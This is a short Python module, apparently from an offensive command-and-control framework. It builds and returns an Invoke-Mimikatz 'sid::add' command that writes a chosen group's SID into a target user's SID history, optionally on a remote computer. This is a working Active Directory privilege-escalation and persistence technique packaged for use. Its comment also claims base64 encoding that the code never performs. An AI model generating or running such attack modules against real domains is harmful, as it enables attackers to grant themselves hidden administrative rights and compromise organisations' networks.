from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # build the custom command with whatever options we want
        command = f'"sid::add /sam:{params["User"]} /new:{params["Group"]}"'
        command = f"-Command '{command}'"
        if params.get("ComputerName"):
            command = f'{command} -ComputerName "{params["ComputerName"]}"'
        # base64 encode the command to pass to Invoke-Mimikatz
        script_end = f"Invoke-Mimikatz {command};"

        return context.finish(script_end)
